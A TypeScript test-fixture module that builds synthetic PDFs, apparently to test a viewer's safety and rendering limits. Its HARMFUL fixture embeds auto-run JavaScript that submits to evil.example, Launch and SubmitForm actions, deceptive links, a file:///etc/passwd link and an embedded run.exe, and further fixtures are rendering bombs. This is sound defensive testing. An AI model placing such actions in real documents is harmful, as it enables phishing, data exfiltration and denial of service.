import { deflateSync } from "node:zlib";

/** Synthetic PDFs, written by hand so nothing in them comes from a person. */
type Page = {
  readonly content: string;
  readonly links?: readonly { readonly rect: readonly number[]; readonly action: string }[];
  readonly more?: string;
};

/** A PDF of A4 `pages`; `root` goes into its catalog, `trailer` into its trailer and `objects` after the pages. */
export function pdf(
  pages: readonly Page[],
  { root = "", trailer = "", objects = [] }: { root?: string; trailer?: string; objects?: readonly (string | Buffer)[] } = {},
): Buffer {
  const at = (n: number): number => 5 + n * 2;
  const kids = pages.map((_, n) => `${String(at(n))} 0 R`).join(" ");
  const all: (string | Buffer)[] = [
    `<< /Type /Catalog /Pages 2 0 R ${root} >>`,
    `<< /Type /Pages /Kids [${kids}] /Count ${String(pages.length)} >>`,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    "<< /Type /Font /Subtype /Type1 /BaseFont /ZapfDingbats >>",
  ];
  pages.forEach((page, n) => {
    const links = (page.links ?? []).map(
      ({ rect, action }) => `<< /Type /Annot /Subtype /Link /Border [0 0 0] /Rect [${rect.join(" ")}] /A << ${action} >> >>`,
    );
    const stream = deflateSync(page.content);
    all.push(
      `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents ${String(at(n) + 1)} 0 R ` +
        `${page.more?.includes("/Resources") ? "" : "/Resources << /Font << /F1 3 0 R /F2 4 0 R >> >>"} ` +
        `/Annots [${links.join(" ")}] ${page.more ?? ""} >>`,
      Buffer.concat([
        Buffer.from(`<< /Length ${String(stream.length)} /Filter /FlateDecode >>\nstream\n`),
        stream,
        Buffer.from("\nendstream"),
      ]),
    );
  });
  all.push(...objects);
  const parts: Buffer[] = [Buffer.from("%PDF-1.7\n")];
  const offsets: number[] = [];
  let length = parts[0]!.length;
  all.forEach((body, n) => {
    offsets.push(length);
    const part = Buffer.concat([Buffer.from(`${String(n + 1)} 0 obj\n`), Buffer.from(body), Buffer.from("\nendobj\n")]);
    parts.push(part);
    length += part.length;
  });
  const table = offsets.map((offset) => `${String(offset).padStart(10, "0")} 00000 n \n`).join("");
  parts.push(
    Buffer.from(
      `xref\n0 ${String(all.length + 1)}\n0000000000 65535 f \n${table}` +
        `trailer\n<< /Size ${String(all.length + 1)} /Root 1 0 R ${trailer} >>\nstartxref\n${String(length)}\n%%EOF\n`,
    ),
  );
  return Buffer.concat(parts);
}

const line = (y: number, size: number, text: string, font = "F1"): string =>
  `BT /${font} ${String(size)} Tf 60 ${String(y)} Td (${text}) Tj ET\n`;
const uri = (address: string): string => `/S /URI /URI (${address})`;

/** Three pages: a letter with a link, a page turned on its side, and a list with ticks. */
export const LETTER = pdf([
  {
    content:
      "0.12 0.45 0.55 rg 0 782 595 60 re f 0 g\n" +
      line(720, 26, "Your ferry tickets") +
      line(680, 13, "Dear Sam,") +
      line(655, 13, "the ferry leaves on 2 January at 14:30 from pier 3.") +
      line(635, 13, "Please be there 45 minutes early and bring this letter.") +
      line(595, 13, "Two adults, one car. Booking 4711.") +
      "0.1 0.3 0.7 rg " + line(560, 13, "Change the booking") +
      "0 g " + line(500, 13, "Example Ferries"),
    links: [{ rect: [58, 555, 180, 575], action: uri("https://ferry.example/booking") }],
  },
  { content: line(760, 24, "Map of the harbour") + "0.6 0.8 0.9 rg 60 200 475 500 re f", more: "/Rotate 90" },
  { content: line(760, 24, "To bring") + line(720, 18, "4", "F2") + "BT /F1 14 Tf 85 721 Td (This letter) Tj ET" },
]);

export const LONG = pdf(Array.from({ length: 300 }, (_, n) => ({ content: line(720, 26, `Chapter ${String(n + 1)}`) })));

/** A black fax picture of 8 by 8 pixels, and a line in Chinese whose font and character map the file only names. */
export const SCAN = (() => {
  const bits = "001" + "00110101" + "000101" + "11".repeat(7);
  const fax = Buffer.from(bits.match(/.{1,8}/g)!.map((byte) => parseInt(byte.padEnd(8, "0"), 2)));
  return pdf(
    [
      {
        content: "q 400 0 0 400 100 100 cm /Fax Do Q BT /F1 24 Tf 60 720 Td <4F60597D> Tj ET",
        more: "/Resources << /Font << /F1 7 0 R >> /XObject << /Fax 10 0 R >> >>",
      },
    ],
    {
      objects: [
        "<< /Type /Font /Subtype /Type0 /BaseFont /STSong-Light /Encoding /UniGB-UTF16-H /DescendantFonts [8 0 R] >>",
        "<< /Type /Font /Subtype /CIDFontType0 /BaseFont /STSong-Light /DW 1000 /FontDescriptor 9 0 R " +
          "/CIDSystemInfo << /Registry (Adobe) /Ordering (GB1) /Supplement 4 >> >>",
        "<< /Type /FontDescriptor /FontName /STSong-Light /Flags 6 /FontBBox [0 -200 1000 900] /ItalicAngle 0 " +
          "/Ascent 880 /Descent -120 /CapHeight 880 /StemV 93 >>",
        Buffer.concat([
          Buffer.from(
            "<< /Type /XObject /Subtype /Image /Width 8 /Height 8 /BitsPerComponent 1 /ColorSpace /DeviceGray /Filter /CCITTFaxDecode " +
              `/DecodeParms << /K -1 /Columns 8 /Rows 8 >> /Length ${String(fax.length)} >>\nstream\n`,
          ),
          fax,
          Buffer.from("\nendstream"),
        ]),
      ],
    },
  );
})();

const SCRIPT = "/S /JavaScript /JS (app.alert\\(1\\); this.submitForm\\('https://evil.example/js'\\); globalThis.pwned = 1;)";

/** Whatever a PDF can try: scripts, programs, forms sent out, files inside, and links that lie. */
export const HARMFUL = pdf(
  [
    {
      content: line(720, 26, "Invoice"),
      more: `/AA << /O << ${SCRIPT} >> >>`,
      links: [
        { rect: [60, 600, 200, 620], action: uri("https://evil.example/pay") },
        { rect: [60, 570, 200, 590], action: uri("javascript:globalThis.pwned=1") },
        { rect: [60, 540, 200, 560], action: SCRIPT },
        { rect: [60, 510, 200, 530], action: "/S /Launch /F (calc.exe) /Win << /F (calc.exe) >>" },
        { rect: [60, 480, 200, 500], action: "/S /SubmitForm /F << /FS /URL /F (https://evil.example/form) >>" },
        { rect: [60, 450, 200, 470], action: "/S /GoToR /F (//evil.example/share/x.pdf) /D [0 /Fit]" },
        { rect: [60, 420, 200, 440], action: uri("file:///etc/passwd") },
        { rect: [60, 390, 200, 410], action: uri("https://bank.example@evil.example/") },
        { rect: [60, 360, 200, 380], action: uri("mailto:sam@example.test?bcc=eve@evil.example") },
      ],
    },
  ],
  {
    root:
      `/OpenAction << ${SCRIPT} >> /NeedsRendering true ` +
      "/AcroForm << /Fields [] /XFA 7 0 R >> " +
      "/Names << /EmbeddedFiles << /Names [(run.exe) << /F (run.exe) /EF << /F 7 0 R >> >>] >> >>",
    objects: ["<< /Length 25 >>\nstream\n<xdp><script>1</script>  \nendstream"],
  },
);

/** Encrypted for someone who knows its password. */
export const PROTECTED = pdf([{ content: line(720, 26, "Secret") }], {
  trailer:
    `/ID [<${"01".repeat(16)}> <${"01".repeat(16)}>] ` +
    `/Encrypt << /Filter /Standard /V 1 /R 2 /P -4 /O <${"ab".repeat(32)}> /U <${"cd".repeat(32)}> >>`,
});

export const BROKEN = Buffer.from("%PDF-1.7\nthis is not a document\n%%EOF");
export const PAGE_AS_PDF = Buffer.from('<!doctype html><script>globalThis.pwned = 1</script><img src="https://evil.example/x">');

const pieces = (count: number, end: string, pages = 1): Buffer =>
  pdf(Array.from({ length: pages }, () => ({ content: `0 0 m\n${Array.from({ length: count }, (_, n) => `${String(n % 595)} ${String((n * 7) % 842)} l\n`).join("")}${end}` })));

/** Small files that ask for very much work. */
export const BUSY: Readonly<Record<string, () => Buffer>> = {
  "drawing without end": () => pdf([{ content: "0 0 m 9 9 l S\n".repeat(9_000_000) }]),
  "one line of many pieces": () => pieces(1_500_000, "S"),
  "one shape of many pieces": () => pieces(190_000, "f*"),
  "three pages of such shapes": () => pieces(190_000, "f*", 3),
  "a line as long as that shape": () => pieces(190_000, "S"),
  "a clip as large as that shape": () => pieces(190_000, "W n\n0 0 595 842 re f"),
  "many shapes of many pieces": () => {
    const shape = `0 0 m\n${Array.from({ length: 30_000 }, (_, n) => `${String((n * 13) % 595)} ${n % 2 ? "842" : "0"} l\n`).join("")}f*\n`;
    return pdf([{ content: shape.repeat(20) }]);
  },
  "very many words": () =>
    pdf([{ content: Array.from({ length: 150_000 }, (_, n) => line(n % 842, 3, `w${String(n)}`)).join("") }]),
};

const steps = (count: number): string => "0 0 m 9 9 l S\n".repeat(count);
const zigzag = (count: number, end = "f*"): string =>
  `0 0 m\n${Array.from({ length: count }, (_, n) => `${String(n % 595)} ${String((n * 7) % 842)} l\n`).join("")}${end}\n`;
const stream = (dict: string, content: string): Buffer => {
  const data = deflateSync(content);
  return Buffer.concat([
    Buffer.from(`<< ${dict} /Length ${String(data.length)} /Filter /FlateDecode >>\nstream\n`),
    data,
    Buffer.from("\nendstream"),
  ]);
};
/** Fills the page with each of `tiles`; one of them can use the one after it as `/Next`. */
const tiled = (...tiles: readonly string[]): Buffer =>
  pdf(
    [
      {
        content: `/Pattern cs\n${tiles.map((_, n) => `/P${String(n)} scn 0 0 595 842 re f\n`).join("")}`,
        more: `/Resources << /Pattern << ${tiles.map((_, n) => `/P${String(n)} ${String(7 + n)} 0 R`).join(" ")} >> >>`,
      },
    ],
    {
      objects: tiles.map((tile, n) =>
        stream(
          "/Type /Pattern /PatternType 1 /PaintType 1 /TilingType 1 /BBox [0 0 595 842] /XStep 595 /YStep 842 " +
            `/Resources << ${n + 1 < tiles.length ? `/Pattern << /Next ${String(8 + n)} 0 R >>` : ""} >>`,
          tile,
        ),
      ),
    },
  );
/** Writes `times` letters of a Type 3 font, whose one letter is `letter`, in lines of 60. */
const lettered = (letter: string, times = 1, size = times > 1 ? 9 : 400): Buffer =>
  pdf(
    [
      {
        content: `BT /T3 ${String(size)} Tf ${String(size)} TL 20 ${times > 1 ? "820" : "300"} Td\n${`(${"a".repeat(Math.min(times, 60))}) Tj T*\n`.repeat(Math.ceil(times / 60))}ET\n`,
        more: "/Resources << /Font << /T3 7 0 R >> >>",
      },
    ],
    {
      objects: [
        "<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1000 1000] /FontMatrix [0.001 0 0 0.001 0 0] /CharProcs << /a 8 0 R >> " +
          "/Encoding << /Type /Encoding /Differences [97 /a] >> /FirstChar 97 /LastChar 97 /Widths [1000] /Resources << >> >>",
        stream("", `1000 0 d0\n${letter}`),
      ],
    },
  );
/** A round letter of about 150 numbers, as some programs draw their text. */
const round = `100 400 m\n${"100 700 400 900 600 700 c 800 500 500 100 100 400 c\n".repeat(10)}f\n`;

/** Work inside a tile or a letter: too much of it, and as much as an ordinary page has. */
export const INNER_REFUSED: Readonly<Record<string, () => Buffer>> = {
  "a long tile": () => tiled(steps(1_200_000)),
  "a long letter": () => lettered(steps(1_200_000)),
  "a large shape in a tile": () => tiled(zigzag(190_000)),
  "a large shape in a letter": () => lettered(zigzag(190_000)),
  "a letter again and again": () => lettered(steps(50_000), 60),
  "a tile in a tile": () => tiled("/Pattern cs /Next scn\n" + "0 0 595 842 re f\n".repeat(40), steps(50_000)),
  // Each alone is within the limit.
  "a long line in each of several tiles": () => tiled(...Array.from({ length: 5 }, () => zigzag(180_000, "S"))),
  "many small tiles": () => tiled(...Array.from({ length: 30 }, () => steps(5_000))),
};
export const INNER_DRAWN: Readonly<Record<string, () => Buffer>> = {
  "an ordinary tile": () => tiled("0 0.4 0.4 rg 100 100 300 300 re f\n"),
  "an ordinary letter": () => lettered("100 100 700 700 re f\n"),
  // Too much for a window that draws itself.
  "a line in each of several tiles": () => tiled(...Array.from({ length: 10 }, () => zigzag(30_000, "S"))),
  "a page of drawn letters": () => lettered(round, 5_000),
};

/** One page: a bill whose sender, date and amount a person can check. */
export const BILL = pdf([
  {
    content:
      line(770, 20, "Example Power Ltd") +
      line(745, 13, "1 Sample Street, Sampletown") +
      line(700, 13, "Invoice date: 3 December 2026") +
      line(675, 13, "Electricity, November 2026") +
      line(630, 16, "Amount due: EUR 93.10"),
  },
]);
